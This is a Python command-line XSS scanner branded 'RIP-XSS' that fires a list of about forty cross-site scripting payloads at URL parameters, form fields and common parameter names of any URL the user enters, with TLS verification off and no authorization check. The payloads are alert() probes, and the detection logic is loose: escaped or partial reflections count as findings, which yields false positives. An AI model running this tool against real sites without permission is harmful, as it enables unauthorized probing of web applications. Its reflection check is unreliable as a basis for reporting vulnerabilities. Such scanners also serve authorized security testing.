#!/usr/bin/env python3
import requests
import re
import sys
import os
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import time
import json

def print_colored(text, color):
    """Print colored text in Termux"""
    colors = {
        'red': '\033[91m',
        'green': '\033[92m',
        'yellow': '\033[93m',
        'blue': '\033[94m',
        'purple': '\033[95m',
        'cyan': '\033[96m',
        'white': '\033[97m',
        'reset': '\033[0m'
    }
    print(f"{colors.get(color, '')}{text}{colors['reset']}")

class XSSScanner:
    def __init__(self, target_url, timeout=10):
        self.target_url = target_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        
        # Advanced XSS payloads
        self.payloads = [
            # Basic Script Tags
            '<script>alert("XSS")</script>',
            '<script>alert(1)</script>',
            '<script>1</script>',
            
            # Event Handlers
            '<img src=x onerror="alert(\'XSS\')">',
            '<img src=x onerror=alert("XSS")>',
            '<img src=x onerror=alert(1)>',
            '<svg onload="alert(\'XSS\')">',
            '<svg onload=alert(1)>',
            '<body onload="alert(\'XSS\')">',
            '<input onfocus="alert(\'XSS\')" autofocus>',
            '<input onfocus=alert(1) autofocus>',
            '<marquee onstart="alert(\'XSS\')"></marquee>',
            '<details open ontoggle="alert(\'XSS\')">',
            '<iframe onload="alert(\'XSS\')">',
            '<iframe onload=alert(1)>',
            '<video onloadstart="alert(\'XSS\')">',
            '<audio onplay="alert(\'XSS\')">',
            
            # Encoded variations
            '"><script>alert("XSS")</script>',
            '\'><script>alert("XSS")</script>',
            '`><script>alert("XSS")</script>',
            
            # JavaScript protocol
            'javascript:alert("XSS")',
            'javascript:alert(1)',
            
            # Data attributes
            '<a href="javascript:alert(\'XSS\')">click</a>',
            '<a href=javascript:alert(1)>click</a>',
            
            # Style-based XSS
            '<style>body{background:url("javascript:alert(\'XSS\')")}</style>',
            '<div style="background:url(javascript:alert(\'XSS\'))">',
            
            # Less common but effective
            '<embed src="javascript:alert(\'XSS\')">',
            '<object data="javascript:alert(\'XSS\')">',
            '<img src="" alt="xss" title="xss" onerror="alert(\'XSS\')">',
            
            # SVG variations
            '<svg><script>alert("XSS")</script></svg>',
            '<svg><script>alert(1)</script></svg>',
            '<svg><animate onbegin="alert(\'XSS\')" attributeName="x" dur="1s">',
            
            # Form-based
            '<form action="javascript:alert(\'XSS\')"><input type="submit">',
            
            # Simple test
            '<h1>XSS</h1>',
            'test123xss'
        ]
    
    def get_forms(self):
        """Extract forms from page"""
        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            response.raise_for_status()
            soup = BeautifulSoup(response.content, 'html.parser')
            forms = soup.find_all('form')
            return forms
        except Exception as e:
            print_colored(f"[!] Error fetching page: {e}", 'red')
            return []
    
    def get_url_parameters(self):
        """Extract URL parameters"""
        parsed_url = urlparse(self.target_url)
        params = {}
        if parsed_url.query:
            for param in parsed_url.query.split('&'):
                if '=' in param:
                    key, value = param.split('=', 1)
                    params[key] = value
        return params
    
    def get_input_fields(self):
        """Get all input fields from page"""
        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            soup = BeautifulSoup(response.content, 'html.parser')
            inputs = soup.find_all(['input', 'textarea', 'select'])
            return inputs
        except:
            return []
    
    def test_url_parameters(self):
        """Test URL parameters for XSS"""
        print_colored("\n[*] Testing URL parameters...", 'cyan')
        params = self.get_url_parameters()
        
        if not params:
            print_colored("[+] No parameters found in URL", 'blue')
            return
        
        payload_count = 0
        for param in params:
            print_colored(f"[*] Testing parameter: {param}", 'yellow')
            for payload in self.payloads:
                test_params = params.copy()
                test_params[param] = payload
                
                try:
                    response = self.session.get(
                        self.target_url.split('?')[0],
                        params=test_params,
                        timeout=self.timeout,
                        verify=False
                    )
                    
                    payload_count += 1
                    if self._check_reflected(response.text, payload):
                        vuln = {
                            'type': 'URL Parameter',
                            'parameter': param,
                            'payload': payload,
                            'url': response.url
                        }
                        self.vulnerabilities.append(vuln)
                        print_colored(f"[!] FOUND: {param} = {payload[:40]}", 'red')
                
                except Exception:
                    pass
                
                time.sleep(0.05)
        
        print_colored(f"[+] Tested {payload_count} payloads on URL parameters", 'green')
    
    def test_forms(self):
        """Test form fields for XSS"""
        print_colored("\n[*] Testing form fields...", 'cyan')
        forms = self.get_forms()
        
        if not forms:
            print_colored("[+] No forms found on page", 'blue')
            return
        
        payload_count = 0
        for form_idx, form in enumerate(forms):
            inputs = form.find_all(['input', 'textarea', 'select'])
            
            if not inputs:
                continue
            
            print_colored(f"[*] Testing form #{form_idx + 1}", 'yellow')
            
            for input_field in inputs:
                field_name = input_field.get('name', f'field_{form_idx}')
                
                for payload in self.payloads:
                    data = {}
                    for inp in inputs:
                        name = inp.get('name', 'unknown')
                        if name == field_name:
                            data[name] = payload
                        else:
                            data[name] = 'test'
                    
                    try:
                        form_action = form.get('action', self.target_url)
                        form_url = urljoin(self.target_url, form_action)
                        method = form.get('method', 'POST').upper()
                        
                        payload_count += 1
                        if method == 'POST':
                            response = self.session.post(
                                form_url,
                                data=data,
                                timeout=self.timeout,
                                verify=False
                            )
                        else:
                            response = self.session.get(
                                form_url,
                                params=data,
                                timeout=self.timeout,
                                verify=False
                            )
                        
                        if self._check_reflected(response.text, payload):
                            vuln = {
                                'type': 'Form Field',
                                'field': field_name,
                                'payload': payload,
                                'method': method,
                                'url': response.url
                            }
                            self.vulnerabilities.append(vuln)
                            print_colored(f"[!] FOUND: {field_name} = {payload[:40]}", 'red')
                    
                    except Exception:
                        pass
                    
                    time.sleep(0.05)
        
        print_colored(f"[+] Tested {payload_count} payloads on form fields", 'green')
    
    def test_common_endpoints(self):
        """Test common vulnerable endpoints"""
        print_colored("\n[*] Testing common endpoints...", 'cyan')
        
        common_params = ['q', 'search', 's', 'query', 'keyword', 'text', 'comment', 'message', 'name', 'email', 'input']
        
        for param in common_params:
            for payload in self.payloads[:10]:  # Test fewer payloads for speed
                try:
                    test_url = f"{self.target_url}?{param}={payload}"
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    
                    if self._check_reflected(response.text, payload):
                        vuln = {
                            'type': 'Common Parameter',
                            'parameter': param,
                            'payload': payload,
                            'url': response.url
                        }
                        self.vulnerabilities.append(vuln)
                        print_colored(f"[!] FOUND: {param} = {payload[:40]}", 'red')
                
                except Exception:
                    pass
                
                time.sleep(0.05)
    
    def _check_reflected(self, response_text, payload):
        """Check if payload is reflected in response"""
        if payload in response_text:
            return True
        
        # Check for HTML entities
        encoded_variations = [
            payload.replace('<', '&lt;').replace('>', '&gt;'),
            payload.replace('"', '&quot;'),
            payload.replace("'", '&#x27;'),
            payload.replace("'", '&#39;'),
        ]
        
        for encoded in encoded_variations:
            if encoded in response_text:
                return True
        
        # Check for partial matches
        if '<' in payload and 'alert' in payload:
            if '<' in response_text and 'alert' in response_text:
                return True
        
        return False
    
    def generate_report(self):
        """Generate scan report"""
        print("\n" + "="*70)
        print_colored("XSS VULNERABILITY SCAN REPORT", 'purple')
        print("="*70)
        print_colored(f"Target: {self.target_url}", 'blue')
        print_colored(f"Total Vulnerabilities Found: {len(self.vulnerabilities)}", 'blue')
        print("-"*70)
        
        if not self.vulnerabilities:
            print_colored("\n[+] No XSS vulnerabilities detected", 'green')
        else:
            print_colored("\n[!] VULNERABILITIES DETECTED:\n", 'red')
            for idx, vuln in enumerate(self.vulnerabilities, 1):
                print_colored(f"\n[{idx}] Type: {vuln['type']}", 'yellow')
                if 'parameter' in vuln:
                    print(f"    Parameter: {vuln['parameter']}")
                if 'field' in vuln:
                    print(f"    Field: {vuln['field']}")
                if 'method' in vuln:
                    print(f"    Method: {vuln['method']}")
                print(f"    Payload: {vuln['payload'][:60]}")
                print(f"    URL: {vuln['url']}")
        
        print("\n" + "="*70)
    
    def scan(self):
        """Start full scan"""
        print_colored(f"\n[*] Starting scan for: {self.target_url}", 'green')
        print_colored("[*] " + "-"*66, 'cyan')
        
        self.test_url_parameters()
        self.test_forms()
        self.test_common_endpoints()
        
        self.generate_report()

def main():
    os.system('clear') if os.name != 'nt' else os.system('cls')
    
    # Print JEHAD banner in red and blue
    print("")
    print("\033[91m" + "      ██ ███████ ██   ██  █████  ██████ " + "\033[0m")
    print("\033[91m" + "      ██ ██      ██   ██ ██   ██ ██    ██" + "\033[0m")
    print("\033[94m" + "      ██ █████   ███████ ███████ ██    ██" + "\033[0m")
    print("\033[94m" + "██    ██ ██      ██   ██ ██   ██ ██    ██" + "\033[0m")
    print("\033[91m" + " ██████  ███████ ██   ██ ██   ██ ██████ " + "\033[0m")
    print("")
    
    print("\033[94m" + "    ╔════════════════════════════════════╗" + "\033[0m")
    print("\033[91m" + "    ║  RIP-XSS Vulnerability Scanner v2.0 ║" + "\033[0m")
    print("\033[94m" + "    ║     By: JEHAD                       ║" + "\033[0m")
    print("\033[94m" + "    ╚════════════════════════════════════╝" + "\033[0m")
    print("")
    
    target = input("[?] Enter target URL (http://example.com): ").strip()
    
    if not target:
        print_colored("[!] Invalid URL. Please enter a valid URL.", 'red')
        return
    
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    try:
        print_colored("[*] Initializing scanner...", 'cyan')
        scanner = XSSScanner(target)
        scanner.scan()
        
    except KeyboardInterrupt:
        print_colored("\n\n[!] Scan interrupted by user", 'red')
    except Exception as e:
        print_colored(f"\n[!] Error: {e}", 'red')

if __name__ == "__main__":
    main()
